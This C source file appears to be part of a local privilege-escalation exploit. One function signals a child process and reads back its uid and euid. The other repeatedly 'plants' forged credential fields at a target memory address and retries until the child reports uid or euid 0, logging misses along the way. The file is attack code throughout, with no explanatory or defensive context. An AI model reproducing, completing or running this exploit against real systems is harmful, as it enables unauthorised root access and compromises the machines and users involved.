#include "timer_probe.h"

int probe_child(int go_fd, int st_fd, int *uid, int *euid)
{
    struct child_probe q;
    struct pollfd pf = {.fd = st_fd, .events = POLLIN};
    size_t got = 0;
    long end = now_ms() + CHILD_PROBE_TIMEOUT_MS;
    char wake = CHILD_WAKE_PROBE;
    ssize_t w;

    do
        w = write(go_fd, &wake, 1);
    while (w < 0 && (errno == EINTR || errno == EAGAIN));
    if (w != 1)
        return -1;
    while (got < sizeof(q) && now_ms() < end)
    {
        int pr = poll(&pf, 1, 200);
        ssize_t r;

        if (pr < 0)
        {
            if (errno == EINTR)
                continue;
            return -1;
        }
        if (!pr)
            continue;
        r = read(st_fd, (char *)&q + got, sizeof(q) - got);
        if (r < 0 && errno == EINTR)
            continue;
        if (r <= 0)
            return -1;
        got += (size_t)r;
    }
    if (got != sizeof(q) || q.magic != CHILD_PROBE)
        return -1;
    *uid = q.uid;
    *euid = q.euid;
    return 0;
}

int fix_fake_field(int go_fd, int st_fd, unsigned long long target,
                   enum probe_field field, const char *what, unsigned char *raw,
                   probe_plant_fn plant)
{
    for (int attempt = 1; attempt <= FAKE_FIELD_PLANT_BUDGET; attempt++)
    {
        enum probe_plant_result pr = plant(target, what, attempt, raw);
        int uid = -1, euid = -1;

        if (pr == PROBE_PLANT_FAIL)
            return -1;
        if (pr == PROBE_PLANT_RETRY)
            continue;
        if (probe_child(go_fd, st_fd, &uid, &euid))
        {
            log_msg("[!] %s probe failed\n", what);
            return -1;
        }
        if (field == PROBE_FIELD_UID ? uid == 0 : euid == 0)
            return 0;
        log_msg("[!] %s plant missed (uid=%d euid=%d, attempt=%d)\n", what, uid,
             euid, attempt);
    }
    log_msg("[-] %s missed after %d plants\n", what, FAKE_FIELD_PLANT_BUDGET);
    return -1;
}
